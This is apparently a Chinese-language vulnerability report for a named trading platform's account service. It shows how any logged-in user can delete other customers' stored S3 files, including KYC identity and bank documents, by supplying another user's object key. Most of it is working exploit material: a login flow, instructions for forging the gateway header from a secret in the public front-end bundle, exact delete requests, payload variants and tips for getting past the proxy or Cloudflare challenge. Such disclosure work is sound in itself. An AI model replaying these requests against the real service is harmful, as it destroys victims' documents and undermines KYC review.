# myaccount /web-api/api/file/delete 对象级授权缺失（任意 S3 对象删除）

## 一句话
删除接口只要求任意有效会话（xtoken），`fileId` 由客户端完全控制；服务端把它当 key 交给 S3 `DeleteObject`
（用服务端自己的凭据），从不校验该 key 是否属于当前登录账号。因此任何登录用户可按 key 删除他人的上传对象。

## 前置条件
1. 一个自注册登录的普通 CLIENT 账号（攻击者 A）及其 xtoken：
```http
POST https://myaccount.startraderapac.com/hgw/auth-api/login/customer/pc/to_login
Content-Type: application/json

{"email":"<A 的邮箱>","loginMode":"EMAILPASSWORD","passwordLogin":"<md5(口令)>","utc":<毫秒时间戳>}
```
```json
{"code":200,"data":{"xtoken":"<JWT>"}}
```
   - 网关通常还需 `x-source: <HS256 JWT>`（payload `{"iss":"pc","b":"STAR","ct":<毫秒>,"iat":<秒>}`，
     secret 从前端公开主包 `/static/js/index.<hash>.js` 现取，不要写死）与 `x-response-format: pc`。
   - 必须直连：`curl --noproxy '*'` 或 requests `trust_env=False`；HTTP/1.1。走本地/CF 出口常见 TLS EOF 或挑战页（假阴性）。

2. 受害者对象的 key，形如 `other/<32hex>.<ext>`。它出现在上传接口返回的**预签名 URL** 里
   （`https://<bucket>.s3.amazonaws.com/other/<32hex>.png?X-Amz-Algorithm=...&X-Amz-Expires=600&X-Amz-Credential=<REDACTED>/...`），
   而这类 URL 会出现在收件人自己的 KYC 页面、审核后台、邮件与日志中。`kyc/` 等其他前缀同样被接受。

## 复现
### 0) （可选）阳性对照：受害者 B 上传自有对象，证明该 key 属于 B
```http
POST https://myaccount.startraderapac.com/web-api/api/file/upload
xtoken: <B.xtoken>
Content-Type: multipart/form-data; boundary=...

file=@sample.png   (Content-Type: image/png，69B 即可)
```
```json
{"code":0,"data":"https://<bucket>.s3.amazonaws.com/other/<32hex>.png?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&X-Amz-Expires=600&X-Amz-Credential=<REDACTED>/..."}
```

### 1) 越权删除：只把 fileId 换成 B 的 key，其余全部不变
```http
POST https://myaccount.startraderapac.com/web-api/api/file/delete
xtoken: <A.xtoken>
Content-Type: application/json

{"fileId":"https://<bucket>.s3.amazonaws.com/other/<32hex>.png?X-Amz-Algorithm=...&X-Amz-Signature=..."}
```
```json
HTTP/1.1 200
{"code":0,"errmsg":null,"data":true,"msg":null}
```
与 A 删除自己对象（`other/2b9b...png`）的回显**完全相同**，服务端未做属主校验。

### 2) fileId 形态兼容矩阵（实测）
| fileId 形态 | 回显 | 说明 |
|---|---|---|
| 完整预签名 URL | `{"code":0,"data":true}` | 忽略 query 与 host |
| 裸 key `other/<32hex>.png` | `{"code":0,"data":true}` | 不需要签名 |
| host/bucket 被任意替换的 URL | `{"code":0,"data":true}` | 服务端只取 path 当 key |
| `kyc/<任意>.png` | `{"code":0,"data":true}` | 无目录/前缀白名单 |
| 不存在的 key | `{"code":0,"data":true}` | S3 DeleteObject 幂等——成功≠对象存在 |
| `../../../../tmp/<x>` | `500 {"errmsg":"Server failed"}` | 本地相对路径不被接受，未见本地文件删除 |
| 空 body `{}` | `500 Server failed` | |

### 3) 为什么可以断定是真调用 S3（而非空实现）
- `fileId` 长度 1004 字节 → `{"code":0,"data":true}`
- `fileId` 长度 2004 字节 → `{"code":500,"errmsg":"Server failed"}`
  与 S3 key 1024 字节上限吻合，说明客户端给的字符串被原样作为 key 交给 S3。

### 4) 阴性对照（确认唯一门槛是登录态）
```http
POST /web-api/api/file/delete   （无 xtoken）
{"fileId":"https://<bucket>.s3.amazonaws.com/other/artex-nonexist-<rand>.png"}
→ HTTP 401 {"code":401,"msg":"token is invalid!tokens not found!","debug_tag_response_source":"api-gateway"}
```

## 判定标准
1. A 的会话删除 B 的 key 返回 `code:0/data:true`；
2. A 删自己 key 的回显与之逐字节一致（排除"参数错也返回 true"的误判，但注意不存在的 key 也返回 true）；
3. 长度边界 1004/2004 由 true 翻 500，证明真实 S3 调用；
4. 无 token 为 401，证明仅此一道门槛。

## 影响
任何登录用户只要获知他人上传对象的 key，即可删除他人的 KYC 证件、地址证明、银行凭证等文档：
破坏 KYC 审核完整性、销毁证据，并可与同名重传组合造成审核资料错配。
（接口层缺陷为直接观测；"对象已从 S3 消失"未直连 S3 验证，按 DeleteObject 幂等语义推断。）

## 常见失败原因
- **只测不存在的 key**：返回 `true` 被当成"删除成功"，或反过来说"无效"——此接口对不存在的 key 也返回 true，必须用真实存在的自有对象做阳控。
- **只测完整预签名 URL**：会误以为"必须有签名"，错过裸 key / 换 host 的攻击面。
- **走代理或 CF 挑战页**：拿到 403/HTML 挑战页当成"有 WAF 保护"，实际是通道问题，改直连 `--noproxy '*'` 并 HTTP/1.1。
- **缺 x-source**：网关层 401/403 与业务层 401 表现不同，先按同站其他 /hgw 接口的头部要求补齐再判断。